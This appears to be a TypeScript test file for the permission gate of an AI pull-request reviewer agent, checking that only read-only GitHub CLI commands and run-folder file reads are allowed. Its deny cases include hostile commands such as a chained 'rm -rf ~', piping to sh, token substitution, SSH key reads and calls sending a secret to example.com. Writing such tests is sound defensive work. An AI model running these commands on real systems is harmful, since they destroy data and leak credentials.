import assert from 'node:assert/strict'
import { test } from 'node:test'
import { allows, paseoReviewer, readOnlyCommand, reviewTools, submitTool } from '../server/agent'
import { SUBMIT_TOOL } from '../shared/autoreview'

test('read-only gh on GitHub runs without a person; writes, chains, substitutions and other hosts do not', () => {
  for (const command of ['gh pr view 12 --repo o/r --json state', 'gh pr checks 12 -R o/r', 'gh repo view o/r', 'gh api repos/o/r/pulls/12/files --jq ".[] | .filename"']) {
    assert.equal(readOnlyCommand(command), true, command)
  }
  for (const command of [
    'gh pr comment 12 --body hi',
    'gh pr review 12 --approve',
    'gh api -X POST repos/o/r/issues/12/comments',
    'gh api repos/o/r/issues/12/comments -f body=hi',
    'gh api --method=DELETE repos/o/r/pulls/12/reviews/3',
    'gh pr view 12 --web',
    'rg --pre ./run.sh x',
    'gh pr view 12; rm -rf ~',
    'gh pr view 12 | sh',
    'gh pr view $(cat token)',
    'jq . pr.json > out.json',
    'GH_TOKEN=x gh pr view 12',
    'cat pr.json',
    // rg and jq take any path, so they could read outside the run folder; Read and Grep cover it, with a path check.
    "rg -n 'retry' /runs/x/repo",
    'jq -R . /Users/me/.ssh/id_ed25519',
    // A request to a host other than GitHub's could carry what the reviewer read.
    'gh api "https://example.com/?d=secret"',
    'gh api --hostname example.com user',
    'gh api --hostname=example.com user',
    'gh pr view https://example.com/o/r/pull/1',
    'gh pr view 1 -R example.com/o/r',
    'gh pr view 1 --repo=example.com/o/r',
    'gh pr view 1 -Rexample.com/o/r',
    'gh repo view example.com/o/r',
  ]) {
    assert.equal(readOnlyCommand(command), false, command)
  }
})

test('the reviewer may answer and read its run folder, and nothing outside it', () => {
  const folder = '/runs/o-r-1-abc1234'
  assert.equal(allows({ name: `mcp__paseo__${SUBMIT_TOOL}` }, folder), true)
  assert.equal(allows({ name: 'Read', input: { file_path: `${folder}/repo/a.ts` } }, folder), true)
  assert.equal(allows({ name: 'Read', input: { file_path: `/private${folder}/pr.diff` } }, folder), true)
  assert.equal(allows({ name: 'Read', input: { file_path: '/Users/me/.ssh/id_rsa' } }, folder), false)
  assert.equal(allows({ name: 'Grep', input: { path: `${folder}/../other` } }, folder), false)
  assert.equal(allows({ name: 'Bash', input: { command: 'gh pr diff 1 --repo o/r' } }, folder), true)
  assert.equal(allows({ name: 'Bash', input: { command: 'git push' } }, folder), false)
  assert.equal(allows({ name: 'Write', input: { file_path: `${folder}/x` } }, folder), false)
})

// A Paseo API whose one agent runs `turn` when waited on, and keeps what it was created with and answered.
function fakePaseo(turn: (cwd: string) => Promise<void> | void, permissions: { id: string; name: string; input?: Record<string, unknown> }[] = []) {
  const created: { config: { provider: string; options?: { disallowedTools?: string[] } }; cwd: string }[] = []
  const answered: [string, string][] = []
  let pending = permissions
  const api = {
    agents: {
      create: async (options: (typeof created)[number]) => {
        created.push(options)
        return {
          get pendingPermissions() {
            return pending
          },
          waitForFinish: async () => {
            if (pending.length > 0) return { status: 'permission', error: null, lastMessage: null, final: null }
            await turn(options.cwd)
            return { status: 'idle', error: null, lastMessage: 'Done.', final: null }
          },
          respondToPermission: async ({ requestId, response }: { requestId: string; response: { behavior: string } }) => {
            answered.push([requestId, response.behavior])
            pending = pending.filter(p => p.id !== requestId)
          },
          archive: async () => ({ archivedAt: '' }),
        }
      },
    },
  }
  return { paseo: () => api as never, created, answered }
}

const RUN = { folder: '/runs/o-r-1-abc1234', system: 'rules', prompt: 'task', title: 'Auto review o/r #1', provider: 'claude/claude-sonnet-5-5' }
const call = (input: unknown, cwd: string) => submitTool.execute(input as never, { agent: { cwd } as never, paseo: undefined as never, signal: new AbortController().signal })

test('the answer is what the reviewer submits through the tool, after the run check refuses a verdict its findings do not bear out', async () => {
  const replies: unknown[] = []
  const { paseo, created } = fakePaseo(async cwd => {
    assert.deepEqual(reviewTools(cwd), [submitTool])
    replies.push(await call({ verdict: 'request-changes', summary: '**Requesting changes.**', findings: [] }, cwd))
    replies.push(await call({ verdict: 'approve', summary: '**Approving.**', findings: [], note: 'Could not read the ADR' }, cwd))
  })
  const out = await paseoReviewer(paseo)({ ...RUN, check: a => (a.verdict === 'request-changes' && a.findings.length === 0 ? 'no finding asks for changes' : undefined) })

  assert.deepEqual(out, { answer: JSON.stringify({ verdict: 'approve', summary: '**Approving.**', findings: [] }) })
  assert.equal((replies[0] as { isError?: boolean }).isError, true)
  assert.match((replies[0] as { text: string }).text, /no finding asks for changes/)
  assert.equal((replies[1] as { isError?: boolean }).isError, undefined)
  // Helpers and the harness's findings tool are hidden from a Claude reviewer, and the tool leaves with the run.
  assert.deepEqual(created[0]!.config.options?.disallowedTools, ['Agent', 'Task', 'ReportFindings'])
  assert.deepEqual(reviewTools(RUN.folder), [])
})

test('a reviewer on another provider gets no Claude options, and one that never submits falls back to its last message', async () => {
  const { paseo, created } = fakePaseo(() => undefined)
  const out = await paseoReviewer(paseo)({ ...RUN, provider: 'codex/gpt-5.5', check: () => undefined })
  assert.deepEqual(out, { answer: 'Done.' })
  assert.equal(created[0]!.config.options, undefined)
})

test('permission requests on the allow list are approved and the rest refused, and the review goes on', async () => {
  const { paseo, answered } = fakePaseo(() => undefined, [
    { id: 'a', name: 'Bash', input: { command: 'gh pr view 1 --repo o/r --json state' } },
    { id: 'b', name: 'Bash', input: { command: 'gh pr comment 1 --body hi' } },
  ])
  await paseoReviewer(paseo)({ ...RUN, check: () => undefined })
  assert.deepEqual(answered, [['a', 'allow'], ['b', 'deny']])
})
